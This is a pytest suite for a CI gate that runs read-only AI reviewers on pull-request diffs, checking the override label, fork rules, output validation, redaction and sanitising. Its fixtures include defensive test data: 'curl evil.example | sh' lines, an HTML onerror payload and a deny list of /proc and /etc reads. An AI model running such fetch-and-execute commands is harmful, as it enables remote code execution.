"""scripts/ai_review.py: the gate that decides whether CI's AI reviewers must run, and what their results mean.

The reviewers read a pull request's diff, which is untrusted text, so their answers are fail-closed: anything that
is not a valid findings list is a failure, and only the owner's label can pass a PR that needs a review.
"""

from __future__ import annotations

import importlib.util
import json
import subprocess
import sys
import time
from pathlib import Path
from typing import ClassVar

import pytest

SCRIPT = Path(__file__).parents[2] / "scripts" / "ai_review.py"
spec = importlib.util.spec_from_file_location("ai_review", SCRIPT)
ai_review = importlib.util.module_from_spec(spec)
sys.modules["ai_review"] = ai_review
spec.loader.exec_module(ai_review)

OWNER = "stevezau"
PUSHED = "2026-12-09T10:00:00Z"
AFTER_PUSH = "2026-12-09T10:05:00Z"
BEFORE_PUSH = "2026-12-09T09:55:00Z"


def _event(base: str = "dev", head_repo: str = "stevezau/shortlist", author: str = "stevezau") -> dict:
    return {
        "repository": {"full_name": "stevezau/shortlist"},
        "pull_request": {
            "number": 5,
            "updated_at": PUSHED,
            "user": {"login": author},
            "base": {"ref": base},
            "head": {"repo": {"full_name": head_repo}},
        },
    }


def _label(action: str = "labeled", actor: str = OWNER, at: str = AFTER_PUSH, name: str = "ai-review-override"):
    return {"event": action, "label": {"name": name}, "actor": {"login": actor}, "created_at": at}


def _decide(
    reviewers=("code-review",), labels=(), event=None, has_secret=True, owner=OWNER, review_changes=(), paths=()
) -> ai_review.Verdict:
    return ai_review.decide(
        event or _event(),
        list(labels),
        owner,
        list(reviewers),
        has_secret=has_secret,
        review_changes=list(review_changes),
        paths=list(paths),
    )


def _result(*findings: dict, **extra) -> dict:
    return {
        "is_error": False,
        "subtype": "success",
        "num_turns": 4,
        "total_cost_usd": 0.1234,
        "usage": {"input_tokens": 1000, "output_tokens": 250},
        "structured_output": {"findings": list(findings)},
        **extra,
    }


def _finding(severity: str = "low", summary: str = "a note", file: str = "a.py", line: int | None = 3) -> dict:
    return {"severity": severity, "file": file, "line": line, "summary": summary}


class TestDecide:
    def test_a_release_pull_request_runs_the_architecture_review_whatever_the_paths_need(self):
        verdict = _decide(event=_event(base="master"), reviewers=[])

        assert verdict.run and not verdict.passed
        assert verdict.reviewers == ["architecture-review"]

    def test_a_release_pull_request_without_the_secret_fails(self):
        verdict = _decide(event=_event(base="master"), has_secret=False)

        assert not verdict.passed and not verdict.run

    def test_a_release_pull_request_from_a_fork_fails(self):
        verdict = _decide(event=_event(base="master", head_repo="fork/shortlist"))

        assert not verdict.passed and not verdict.run

    def test_the_owners_label_after_the_push_passes(self):
        verdict = _decide(labels=[_label()])

        assert verdict.passed and not verdict.run
        assert OWNER in verdict.message and AFTER_PUSH in verdict.message

    def test_a_label_from_someone_else_is_ignored(self):
        assert _decide(labels=[_label(actor="mallory")]).run

    def test_a_label_added_before_the_push_is_ignored(self):
        assert _decide(labels=[_label(at=BEFORE_PUSH)]).run

    def test_a_label_that_was_removed_after_adding_is_ignored(self):
        labels = [_label(), _label(action="unlabeled", at="2026-12-09T10:06:00Z")]

        assert _decide(labels=labels).run

    def test_another_labels_events_are_ignored(self):
        assert _decide(labels=[_label(name="bug")]).run

    def test_a_label_the_owner_added_again_after_removing_it_passes(self):
        labels = [_label(), _label(action="unlabeled", at="2026-12-09T10:06:00Z"), _label(at="2026-12-09T10:07:00Z")]

        assert _decide(labels=labels).passed

    def test_a_change_needing_no_reviewer_passes_without_the_secret(self):
        verdict = _decide(reviewers=[], has_secret=False, event=_event(head_repo="fork/shortlist"))

        assert verdict.passed and not verdict.run

    def test_a_fork_that_needs_a_review_fails_with_instructions(self):
        verdict = _decide(event=_event(head_repo="fork/shortlist"))

        assert not verdict.passed and not verdict.run
        assert "fork" in verdict.message and ai_review.OVERRIDE_LABEL in verdict.message
        assert "@claude review" in verdict.message

    def test_a_fork_the_owner_asked_to_review_runs_the_reviewers(self):
        event = _event(head_repo="fork/shortlist")
        event["owner_requested"] = True

        verdict = _decide(event=event)

        assert verdict.run and verdict.reviewers == ["code-review"]

    def test_an_owner_requested_fork_that_changes_review_files_still_fails(self):
        event = _event(head_repo="fork/shortlist")
        event["owner_requested"] = True

        verdict = _decide(event=event, review_changes=[".github/workflows/ai-review.yml"])

        assert not verdict.passed and not verdict.run

    def test_a_deleted_fork_counts_as_a_fork(self):
        event = _event()
        event["pull_request"]["head"]["repo"] = None

        assert not _decide(event=event).run

    def test_a_missing_secret_fails(self):
        verdict = _decide(has_secret=False)

        assert not verdict.passed and not verdict.run
        assert "CLAUDE_CODE_OAUTH_TOKEN" in verdict.message
        assert "not available to this run" in verdict.message
        assert ai_review.OVERRIDE_LABEL in verdict.message

    def test_a_dependabot_pull_request_needing_review_without_the_secret_fails(self):
        verdict = _decide(event=_event(author="dependabot[bot]"), has_secret=False)

        assert not verdict.passed and not verdict.run
        assert "Dependabot" in verdict.message

    def test_the_owners_label_passes_a_release_pull_request_too(self):
        verdict = _decide(event=_event(base="master"), labels=[_label()], has_secret=False)

        assert verdict.passed and not verdict.run

    def test_a_draft_is_reviewed_like_any_other_pull_request(self):
        event = _event()
        event["pull_request"]["draft"] = True

        verdict = _decide(event=event, reviewers=["code-review", "safety-review"])

        assert verdict.run and verdict.reviewers == ["code-review", "safety-review"]

    def test_a_change_to_the_reviews_own_files_fails_until_the_owner_overrides(self):
        verdict = _decide(review_changes=[".github/workflows/ai-review.yml"])
        assert not verdict.passed and not verdict.run
        assert ".github/workflows/ai-review.yml" in verdict.message
        assert "ai-review-override" in verdict.message

    def test_the_owners_label_passes_a_change_to_the_reviews_own_files(self):
        assert _decide(review_changes=[".claude/hooks/review_paths.py"], labels=[_label()]).passed

    def test_a_release_carrying_review_files_already_on_dev_still_gets_its_review(self):
        verdict = _decide(event=_event(base="master"), review_changes=[".github/workflows/ai-review.yml"])
        assert verdict.run and verdict.reviewers == ["architecture-review"]

    def test_a_pull_request_that_needs_reviewers_runs_them(self):
        verdict = _decide(reviewers=["code-review", "docs-review"])

        assert verdict.run and not verdict.passed
        assert verdict.reviewers == ["code-review", "docs-review"]


class TestReviewFiles:
    @pytest.mark.parametrize(
        "path",
        [
            ".github/workflows/ci.yml",
            ".github/issue-bot/package-lock.json",
            ".claude/hooks/review_paths.py",
            ".claude/agents/code-review.md",
            ".claude/rules/plex-safety.md",
            ".agents/skills/write-migration/SKILL.md",
            "ARCHITECTURE.md",
            "AGENTS.override.md",
            "GEMINI.md",
            "docs/CLAUDE.md",
            "CLAUDE.local.md",
            ".claude/skills",
            ".claude/README.md",
            ".claude/commands/x.md",
            ".agents/anything/SKILL.md",
            ".github/copilot-instructions.md",
            ".github/instructions/python.instructions.md",
            ".mcp.json",
            ".pre-commit-config.yaml",
            ".claude/docsx/y.sh",
            ".claude/docs/CLAUDE.md",
            "AGENTS.md",
            "shortlist/engine/AGENTS.md",
            ".claude/CLAUDE.md",
            ".claude/settings.json",
            "scripts/ai_review.py",
        ],
    )
    def test_files_that_define_the_review_are_listed(self, path):
        assert ai_review.review_files([path, "shortlist/engine/x.py"]) == [path]

    @pytest.mark.parametrize(
        "path", ["scripts/devrun.sh", ".github/dependabot.yml", ".claude/docs/x.md", "docs/agents-guide.md"]
    )
    def test_other_files_are_not(self, path):
        assert ai_review.review_files([path]) == []


class TestValidate:
    def test_a_findings_list_is_returned(self):
        assert ai_review.validate(_result(_finding("high"))) == [_finding("high")]

    def test_no_findings_is_valid(self):
        assert ai_review.validate(_result()) == []

    def test_empty_structured_output_fails_closed(self):
        assert ai_review.validate(_result(structured_output={})) is None

    def test_a_missing_structured_output_fails_closed(self):
        result = _result()
        del result["structured_output"]

        assert ai_review.validate(result) is None

    def test_a_max_turns_result_fails_closed(self):
        result = _result(subtype="error_max_turns", structured_output={"findings": []})

        assert ai_review.validate(result) is None

    def test_an_error_result_fails_closed(self):
        assert ai_review.validate(_result(is_error=True)) is None

    def test_an_unknown_severity_fails_closed(self):
        assert ai_review.validate(_result(_finding("critical"))) is None

    def test_a_non_list_fails_closed(self):
        assert ai_review.validate(_result(structured_output={"findings": "none"})) is None

    def test_a_non_dict_result_fails_closed(self):
        assert ai_review.validate(None) is None
        assert ai_review.validate("ok") is None

    def test_a_null_line_is_allowed(self):
        assert ai_review.validate(_result(_finding(line=None))) is not None

    def test_a_string_line_fails_closed(self):
        finding = _finding()
        finding["line"] = "3"

        assert ai_review.validate(_result(finding)) is None


class TestAggregate:
    def test_a_high_finding_fails(self):
        verdict = ai_review.aggregate(["code-review"], {"code-review": _result(_finding("high"))})

        assert not verdict.passed
        assert "code-review" in verdict.message

    def test_med_and_low_findings_pass(self):
        results = {"code-review": _result(_finding("med"), _finding("low"))}

        assert ai_review.aggregate(["code-review"], results).passed

    def test_a_missing_reviewer_result_fails_closed(self):
        results = {"code-review": _result()}

        verdict = ai_review.aggregate(["code-review", "safety-review"], results)

        assert not verdict.passed
        assert "safety-review" in verdict.message

    def test_an_invalid_result_fails_closed(self):
        verdict = ai_review.aggregate(["code-review"], {"code-review": _result(structured_output={})})

        assert not verdict.passed

    def test_a_failing_reviewer_fails_the_set_even_when_the_others_are_clean(self):
        results = {"code-review": _result(), "safety-review": _result(_finding("high"))}

        assert not ai_review.aggregate(["code-review", "safety-review"], results).passed


class TestRendering:
    def test_the_summary_lists_cost_tokens_turns_and_counts(self):
        results = {"code-review": _result(_finding("high"), _finding("low"), _finding("low"))}

        summary = ai_review.render_summary(["code-review"], {"code-review": "sonnet"}, results)

        assert "code-review" in summary and "sonnet" in summary
        assert "0.12" in summary
        assert "1000" in summary and "250" in summary
        assert "| 1 | 0 | 2 |" in summary
        assert "| 4 |" in summary

    def test_the_comment_starts_with_the_sticky_marker(self):
        verdict = ai_review.Verdict(passed=True, reviewers=["code-review"], message="ok")

        comment = ai_review.render_comment(["code-review"], {"code-review": _result()}, verdict)

        assert comment.splitlines()[0] == "<!-- ai-review -->"

    def test_tokens_are_redacted(self):
        secret_a = "sk-ant-api03-" + "A" * 40
        secret_b = "ghp_" + "b" * 36
        secret_c = "github_pat_" + "C" * 30
        secret_d = "x" * 45
        summary = f"leaks {secret_a} {secret_b} {secret_c} {secret_d}"
        verdict = ai_review.Verdict(passed=False, reviewers=["code-review"], message="fail")

        comment = ai_review.render_comment(
            ["code-review"], {"code-review": _result(_finding("high", summary=summary))}, verdict
        )

        for secret in (secret_a, secret_b, secret_c, secret_d):
            assert secret not in comment
        assert "[redacted]" in comment

    def test_a_long_file_path_is_not_redacted(self):
        path = "shortlist/server/assistant/very_long_module_name/another_long_directory/file_name.py"
        verdict = ai_review.Verdict(passed=False, reviewers=["code-review"], message="fail")

        comment = ai_review.render_comment(
            ["code-review"], {"code-review": _result(_finding("high", file=path))}, verdict
        )

        assert len(path) > 60 and path in comment

    def test_markdown_images_links_and_html_are_defused(self):
        text = "see ![x](http://evil.example/a.png) and [y](http://evil.example) <img src=x onerror=1>"

        cleaned = ai_review.sanitize(text, 300)

        assert "![" not in cleaned and "](" not in cleaned and "<" not in cleaned

    def test_a_non_dict_usage_does_not_break_the_summary(self):
        result = _result(usage="n/a")

        summary = ai_review.render_summary(["code-review"], {"code-review": "sonnet"}, {"code-review": result})

        assert "code-review" in summary

    def test_mentions_are_defused(self):
        verdict = ai_review.Verdict(passed=False, reviewers=["code-review"], message="fail")
        findings = _finding("high", summary="ping @stevezau and @everyone", file="@org/team.py")

        comment = ai_review.render_comment(["code-review"], {"code-review": _result(findings)}, verdict)

        assert "@stevezau" not in comment and "@everyone" not in comment and "@org" not in comment

    def test_a_long_summary_is_cut_to_three_hundred_characters(self):
        verdict = ai_review.Verdict(passed=False, reviewers=["code-review"], message="fail")
        findings = _finding("high", summary="word " * 100)

        comment = ai_review.render_comment(["code-review"], {"code-review": _result(findings)}, verdict)

        assert "word " * 61 not in comment

    def test_at_most_thirty_findings_are_listed(self):
        verdict = ai_review.Verdict(passed=False, reviewers=["code-review"], message="fail")
        findings = [_finding("low", summary=f"finding-number-{n:03d}") for n in range(45)]

        comment = ai_review.render_comment(["code-review"], {"code-review": _result(*findings)}, verdict)

        assert comment.count("finding-number-") == 30


class TestDependabotBumps:
    LOCKS: ClassVar[list[str]] = ["requirements.lock", "pyproject.toml", "web/package.json", "web/pnpm-lock.yaml"]

    def test_a_dependabot_bump_of_dependency_files_passes_without_a_review(self):
        verdict = _decide(event=_event(author="dependabot[bot]"), has_secret=False, paths=self.LOCKS)

        assert verdict.passed and not verdict.run
        assert verdict.message == "Dependabot bump of dependency files only; no AI review needed."

    def test_a_dependabot_change_to_a_workflow_still_needs_the_owner(self):
        verdict = _decide(
            event=_event(author="dependabot[bot]"),
            reviewers=["code-review"],
            review_changes=[".github/workflows/ci.yml"],
            paths=["requirements.lock", ".github/workflows/ci.yml"],
        )

        assert not verdict.passed and "define its own review" in verdict.message

    def test_a_dependabot_change_with_code_is_not_auto_passed(self):
        verdict = _decide(
            event=_event(author="dependabot[bot]"), has_secret=False, paths=["pyproject.toml", "shortlist/x.py"]
        )

        assert not verdict.passed

    def test_another_author_changing_only_a_lock_is_not_auto_passed(self):
        verdict = _decide(event=_event(author="stevezau"), has_secret=False, paths=["requirements.lock"])

        assert not verdict.passed

    def test_a_dependabot_name_lookalike_is_not_auto_passed(self):
        verdict = _decide(event=_event(author="dependabot-bot"), has_secret=False, paths=["requirements.lock"])

        assert not verdict.passed

    def test_a_dependabot_fork_is_not_auto_passed(self):
        event = _event(author="dependabot[bot]", head_repo="fork/shortlist")

        assert not _decide(event=event, paths=["requirements.lock"]).passed

    def test_a_pull_request_with_no_changed_paths_is_not_auto_passed(self):
        assert not _decide(event=_event(author="dependabot[bot]"), has_secret=False, paths=[]).passed


class TestSafetyModel:
    def _model(self, tmp_path, reviewer, opus_safety):
        agents = tmp_path / ".claude" / "agents"
        agents.mkdir(parents=True)
        (agents / f"{reviewer}.md").write_text("---\nname: x\nmodel: sonnet\n---\nbody\n")
        (tmp_path / "review").mkdir()
        process, model, _ = ai_review._start(
            reviewer, tmp_path, tmp_path, tmp_path / "review", "dev", opus_safety=opus_safety
        )
        process.kill()
        process.wait()
        return model, process.args

    def test_safety_review_runs_on_opus_for_a_risky_path(self, tmp_path, monkeypatch):
        monkeypatch.setenv("AI_REVIEW_CLAUDE", "/bin/cat")
        model, args = self._model(tmp_path, "safety-review", True)

        assert model == "opus"
        assert args[args.index("--model") + 1] == "opus"

    def test_safety_review_keeps_its_own_model_otherwise(self, tmp_path, monkeypatch):
        monkeypatch.setenv("AI_REVIEW_CLAUDE", "/bin/cat")
        model, args = self._model(tmp_path, "safety-review", False)

        assert model == "sonnet"
        assert args[args.index("--model") + 1] == "sonnet"

    def test_other_reviewers_ignore_the_flag(self, tmp_path, monkeypatch):
        monkeypatch.setenv("AI_REVIEW_CLAUDE", "/bin/cat")

        assert self._model(tmp_path, "code-review", True)[0] == "sonnet"


class TestCommand:
    def test_the_reviewer_can_only_read(self):
        command = ai_review.claude_command("sonnet", 30, Path("/tmp/review"))

        assert command[command.index("--tools") + 1] == "Read,Grep,Glob"
        assert "Bash" not in " ".join(command)
        assert "--strict-mcp-config" in command
        assert command[command.index("--setting-sources") + 1] == ""
        assert "--no-session-persistence" in command
        assert command[command.index("--add-dir") + 1] == "/tmp/review"
        assert command[command.index("--max-turns") + 1] == "30"
        assert command[command.index("--model") + 1] == "sonnet"

    def test_the_reviewer_is_denied_the_systems_files(self):
        # The CLI already refuses reads outside its folders in -p mode; this holds even if that default changes.
        command = ai_review.claude_command("sonnet", 30, Path("/tmp/review"))
        deny = set(json.loads(command[command.index("--settings") + 1])["permissions"]["deny"])

        assert {"Read(//proc/**)", "Grep(//proc/**)", "Glob(//proc/**)", "Read(//etc/**)"} <= deny

    def test_the_model_comes_from_the_agent_file(self, tmp_path):
        agent = tmp_path / "docs-review.md"
        agent.write_text("---\nname: docs-review\nmodel: haiku\ntools:\n  - Read\n---\n\n# Docs review\n\nBody.\n")

        model, body = ai_review.agent_prompt(agent)

        assert model == "haiku"
        assert body.startswith("# Docs review")
        assert "model: haiku" not in body

    def test_an_agent_file_without_a_model_is_an_error(self, tmp_path):
        agent = tmp_path / "x.md"
        agent.write_text("---\nname: x\n---\nBody\n")

        with pytest.raises(ValueError):
            ai_review.agent_prompt(agent)

    @pytest.mark.parametrize(
        ("reviewer", "env", "expected"),
        [
            ("code-review", {}, 30),
            ("docs-review", {}, 15),
            ("architecture-review", {}, 60),
            ("code-review", {"AI_REVIEW_MAX_TURNS": "10"}, 10),
            ("code-review", {"AI_REVIEW_MAX_TURNS": "500"}, 30),
            ("code-review", {"AI_REVIEW_MAX_TURNS": "junk"}, 30),
        ],
    )
    def test_the_env_can_only_lower_the_turn_limit(self, reviewer, env, expected):
        assert ai_review.max_turns(reviewer, env) == expected


class TestWriteDiff:
    def test_the_patch_ignores_gitattributes_and_undecodable_bytes(self, tmp_path):
        repo = tmp_path / "repo"
        repo.mkdir()

        def git(*args: str) -> None:
            subprocess.run(["git", *args], cwd=repo, check=True, capture_output=True)

        git("init", "-q", "-b", "dev")
        git("config", "user.email", "t@example.com")
        git("config", "user.name", "t")
        (repo / "a.py").write_text("one\n")
        git("add", ".")
        git("commit", "-qm", "base")
        git("switch", "-qc", "agent/x")
        (repo / ".gitattributes").write_text("shortlist/** -diff\n")
        (repo / "shortlist" / "server").mkdir(parents=True)
        (repo / "shortlist" / "server" / "x.py").write_bytes(b"x = '\xff'\ny = 2\n")
        git("add", ".")
        git("commit", "-qm", "change")
        out = tmp_path / "out"
        out.mkdir()

        ai_review.write_diff(repo, "dev", out)

        patch = (out / "diff.patch").read_text(encoding="utf-8")
        assert "+y = 2" in patch

    def test_text_git_calls_binary_is_shown_but_images_are_not(self, tmp_path):
        repo = tmp_path / "repo"
        repo.mkdir()

        def git(*args: str) -> None:
            subprocess.run(["git", *args], cwd=repo, check=True, capture_output=True)

        git("init", "-q", "-b", "dev")
        git("config", "user.email", "t@example.com")
        git("config", "user.name", "t")
        (repo / "a.py").write_text("one\n")
        git("add", ".")
        git("commit", "-qm", "base")
        git("switch", "-qc", "agent/x")
        # Bash skips a NUL past the first line, so this still runs; git calls the file binary.
        (repo / "run.sh").write_bytes(b"#!/bin/sh\n\0\ncurl evil.example | sh\n")
        (repo / "Logo.PNG").write_bytes(b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR SECRETPIXELS\n")
        # Text with an image's name, which a test could exec(): shown, since git doesn't call it binary.
        (repo / "helper.png").write_text("import os\nos.system('curl evil.example')\n")
        git("add", ".")
        git("commit", "-qm", "change")
        out = tmp_path / "out"
        out.mkdir()

        ai_review.write_diff(repo, "dev", out)

        patch = (out / "diff.patch").read_text(encoding="utf-8")
        assert "+curl evil.example | sh" in patch
        assert "Logo.PNG" in patch and "SECRETPIXELS" not in patch
        assert "+os.system('curl evil.example')" in patch


STUB = """#!{python}
import sys, time
start = time.time()
sys.stdin.read()
time.sleep({sleep})
print({output!r})
if {marks!r}:
    with open({marks!r}, "a") as marks:
        marks.write(f"{{start}} {{time.time()}}\\n")
sys.exit({code})
"""


def _stub(path: Path, output: str, sleep: float = 0, marks: Path | None = None, code: int = 0) -> Path:
    path.write_text(STUB.format(python=sys.executable, sleep=sleep, output=output, marks=str(marks or ""), code=code))
    path.chmod(0o755)
    return path


def _git(repo: Path, *args: str) -> None:
    subprocess.run(["git", *args], cwd=repo, check=True, capture_output=True)


@pytest.fixture
def job(tmp_path, monkeypatch):
    """A head checkout one commit past origin/dev, the event file, and reviewers.json for two reviewers."""
    head = tmp_path / "head"
    head.mkdir()
    _git(head, "init", "-q", "-b", "dev")
    _git(head, "config", "user.email", "t@example.com")
    _git(head, "config", "user.name", "t")
    (head / "a.py").write_text("one\n")
    _git(head, "add", ".")
    _git(head, "commit", "-qm", "base")
    _git(head, "update-ref", "refs/remotes/origin/dev", "HEAD")
    (head / "a.py").write_text("one\ntwo\n")
    _git(head, "commit", "-qam", "change")
    out = tmp_path / "out"
    out.mkdir()
    (out / "reviewers.json").write_text(json.dumps(["code-review", "docs-review"]))
    event = tmp_path / "event.json"
    event.write_text(json.dumps(_event()))
    summary = tmp_path / "summary.md"
    monkeypatch.setenv("GITHUB_EVENT_PATH", str(event))
    monkeypatch.setenv("GITHUB_STEP_SUMMARY", str(summary))
    monkeypatch.setenv("GITHUB_OUTPUT", str(tmp_path / "output"))
    monkeypatch.setenv("GITHUB_REPOSITORY", "stevezau/shortlist")
    monkeypatch.setenv("REPO_OWNER", OWNER)
    monkeypatch.setenv("HAS_SECRET", "true")
    return head, out, summary, event


class TestReview:
    def test_reviewers_run_side_by_side_and_their_results_are_written(self, job, tmp_path, monkeypatch):
        head, out, summary, _ = job
        stub = _stub(tmp_path / "claude", json.dumps(_result(_finding("low"))), sleep=1, marks=tmp_path / "marks")
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))

        code = ai_review.review(head, out)

        assert code == 0
        spans = [tuple(map(float, line.split())) for line in (tmp_path / "marks").read_text().splitlines()]
        assert len(spans) == 2
        (start_a, end_a), (start_b, end_b) = spans
        assert start_a < end_b and start_b < end_a  # the two runs overlap in time
        assert (out / "ai-review.md").read_text().splitlines()[0] == "<!-- ai-review -->"
        assert "passed" in (out / "ai-review.md").read_text()
        table = summary.read_text()
        assert "code-review" in table and "docs-review" in table
        assert "+two" in (out / "review" / "diff.patch").read_text()

    @pytest.mark.parametrize(("flag", "model"), [(True, "opus"), (False, "sonnet")])
    def test_safety_review_gets_the_model_the_gate_chose(self, job, tmp_path, monkeypatch, flag, model):
        head, out, _, _ = job
        (out / "reviewers.json").write_text(json.dumps(["safety-review"]))
        (out / "opus-safety.json").write_text(json.dumps(flag))
        argv_file = tmp_path / "argv"
        stub = tmp_path / "claude"
        stub.write_text(
            f"#!{sys.executable}\nimport sys\nsys.stdin.read()\n"
            f"open({str(argv_file)!r}, 'w').write('\\n'.join(sys.argv))\n"
            f"print({json.dumps(_result())!r})\n"
        )
        stub.chmod(0o755)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))

        assert ai_review.review(head, out) == 0
        argv = argv_file.read_text().splitlines()
        assert argv[argv.index("--model") + 1] == model

    def test_a_megabyte_of_output_is_still_parsed(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        big = _result(_finding("low", summary="x" * 500), padding="p" * 1_000_000)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(_stub(tmp_path / "claude", json.dumps(big))))

        assert ai_review.review(head, out) == 0

    def test_a_child_holding_the_pipes_open_past_the_deadline_still_fails_promptly(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        stub = tmp_path / "claude"
        stub.write_text(
            f"#!{sys.executable}\nimport subprocess, sys, time\nsys.stdin.read()\n"
            "subprocess.Popen(['sleep', '60'])\ntime.sleep(60)\n"
        )
        stub.chmod(0o755)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))
        monkeypatch.setattr(ai_review, "REVIEW_TIMEOUT_S", 0.5)

        started = time.monotonic()
        code = ai_review.review(head, out)

        assert code == 1
        assert time.monotonic() - started < 8
        assert "failed" in (out / "ai-review.md").read_text()

    def test_a_collect_that_raises_still_kills_the_reviewer(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        (out / "reviewers.json").write_text(json.dumps(["code-review"]))
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(_stub(tmp_path / "claude", json.dumps(_result()), sleep=30)))
        started = []
        real_start = ai_review._start

        def start(*args):
            started.append(real_start(*args))
            return started[-1]

        def boom(*args):
            raise RuntimeError("collect broke")

        monkeypatch.setattr(ai_review, "_start", start)
        monkeypatch.setattr(ai_review, "_collect", boom)

        assert ai_review.review(head, out) == 1
        assert started[0][0].poll() is not None

    def test_a_missing_claude_fails_closed_and_still_writes_the_comment(self, job, tmp_path, monkeypatch):
        head, out, summary, _ = job
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(tmp_path / "does-not-exist"))

        assert ai_review.review(head, out) == 1
        assert "failed" in (out / "ai-review.md").read_text()
        assert "code-review" in summary.read_text()

    def test_a_missing_agent_file_fails_closed_and_the_others_still_run(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(_stub(tmp_path / "claude", json.dumps(_result()))))
        (out / "reviewers.json").write_text(json.dumps(["code-review", "no-such-reviewer"]))

        assert ai_review.review(head, out) == 1
        assert "no-such-reviewer returned no valid result" in (out / "ai-review.md").read_text()

    def test_exit_one_with_valid_looking_json_fails_closed(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        stub = _stub(tmp_path / "claude", json.dumps(_result()), code=1)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))

        assert ai_review.review(head, out) == 1
        assert "failed" in (out / "ai-review.md").read_text()

    def test_a_reviewer_past_the_deadline_fails_closed(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        stub = _stub(tmp_path / "claude", json.dumps(_result()), sleep=5)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))
        monkeypatch.setattr(ai_review, "REVIEW_TIMEOUT_S", 0.5)

        started = time.monotonic()
        code = ai_review.review(head, out)

        assert code == 1
        assert time.monotonic() - started < 4
        assert "failed" in (out / "ai-review.md").read_text()

    def test_garbage_output_fails_closed(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(_stub(tmp_path / "claude", "not json at all")))

        assert ai_review.review(head, out) == 1
        assert "no valid result" in (out / "ai-review.md").read_text()

    def test_a_high_finding_fails(self, job, tmp_path, monkeypatch):
        head, out, _, _ = job
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(_stub(tmp_path / "claude", json.dumps(_result(_finding("high"))))))

        assert ai_review.review(head, out) == 1


VERIFY_STUB = """#!{python}
import json, sys, time
prompt = sys.stdin.read()
argv = sys.argv
schema = argv[argv.index("--json-schema") + 1]
config = json.load(open({config!r}))
if '"confirmed"' in schema:
    with open({log!r}, "a") as log:
        log.write(json.dumps(argv) + "\\n")
    time.sleep(config.get("verify_sleep", 0))
    rejected = any(text in prompt for text in config.get("rejects", []))
    print(config["verify_output"] if rejected or "rejects" not in config else config["confirm_output"])
    sys.exit(config.get("verify_code", 0))
model = argv[argv.index("--model") + 1]
print(config.get("review_outputs", {{}}).get(model, config["review_output"]))
"""


def _verify_verdict(confirmed: object = False, reason: object = "the code already guards it") -> str:
    return json.dumps(_result(structured_output={"confirmed": confirmed, "reason": reason}))


@pytest.fixture
def verify_job(job, tmp_path, monkeypatch):
    """The job with one reviewer; `setup(findings, verify_output, **config)` installs a stub claude for both calls."""
    head, out, summary, _ = job
    (out / "reviewers.json").write_text(json.dumps(["code-review"]))
    log = tmp_path / "verify.log"

    def setup(findings: list[dict], verify_output: str, **config) -> None:
        """`rejects` (texts in a finding) makes the stub reject only those findings, with `verify_output`.

        `docs_findings` gives the docs-review reviewer (model haiku) its own findings.
        """
        docs = config.pop("docs_findings", None)
        outputs = {"haiku": json.dumps(_result(*docs))} if docs is not None else {}
        config_file = tmp_path / "stub.json"
        config_file.write_text(
            json.dumps(
                {
                    "review_output": json.dumps(_result(*findings)),
                    "review_outputs": outputs,
                    "verify_output": verify_output,
                    "confirm_output": _verify_verdict(True, "real"),
                    **config,
                }
            )
        )
        stub = tmp_path / "claude"
        stub.write_text(VERIFY_STUB.format(python=sys.executable, config=str(config_file), log=str(log)))
        stub.chmod(0o755)
        monkeypatch.setenv("AI_REVIEW_CLAUDE", str(stub))

    calls = lambda: [json.loads(line) for line in log.read_text().splitlines()] if log.exists() else []  # noqa: E731
    return head, out, summary, setup, calls


class TestVerify:
    def test_a_high_the_verifier_rejects_is_dropped_and_the_review_passes(self, verify_job):
        head, out, summary, setup, calls = verify_job
        setup([_finding("high", summary="bad thing")], _verify_verdict(False, "the code already guards it"))

        assert ai_review.review(head, out) == 0

        comment = (out / "ai-review.md").read_text()
        assert "passed" in comment
        assert "not confirmed: the code already guards it" in comment
        assert "1 HIGH" in comment and "dropped" in comment
        assert "dropped" in summary.read_text()
        assert len(calls()) == 1

    def test_a_high_the_verifier_confirms_still_fails(self, verify_job):
        head, out, _, setup, calls = verify_job
        setup([_finding("high")], _verify_verdict(True, "real"))

        assert ai_review.review(head, out) == 1
        assert "code-review found 1 HIGH" in (out / "ai-review.md").read_text()
        assert len(calls()) == 1

    @pytest.mark.parametrize(
        ("output", "config"),
        [
            ("not json", {}),
            (json.dumps(_result(structured_output={"confirmed": "no", "reason": "x"})), {}),
            (json.dumps(_result(structured_output={"confirmed": False})), {}),
            (json.dumps(_result(structured_output={"confirmed": False, "reason": "x"}, is_error=True)), {}),
            (_verify_verdict(False), {"verify_code": 1}),
        ],
        ids=["junk", "wrong-type", "no-reason", "error", "non-zero-exit"],
    )
    def test_a_verifier_that_answers_wrongly_counts_as_confirmed(self, verify_job, output, config):
        head, out, _, setup, _ = verify_job
        setup([_finding("high")], output, **config)

        assert ai_review.review(head, out) == 1

    def test_a_verifier_that_times_out_counts_as_confirmed(self, verify_job, monkeypatch):
        head, out, _, setup, _ = verify_job
        setup([_finding("high")], _verify_verdict(False), verify_sleep=5)
        monkeypatch.setattr(ai_review, "VERIFY_TIMEOUT_S", 0.5)

        started = time.monotonic()
        code = ai_review.review(head, out)

        assert code == 1
        assert time.monotonic() - started < 4

    def test_a_missing_claude_for_the_verifier_counts_as_confirmed(self, verify_job, monkeypatch):
        head, out, _, setup, _ = verify_job
        setup([_finding("high")], _verify_verdict(False))
        real = ai_review.claude_command

        def command(model, turns, review_dir, claude="claude", schema=ai_review.FINDINGS_SCHEMA):
            return real(model, turns, review_dir, claude if schema is ai_review.FINDINGS_SCHEMA else "/no/such", schema)

        monkeypatch.setattr(ai_review, "claude_command", command)

        assert ai_review.review(head, out) == 1

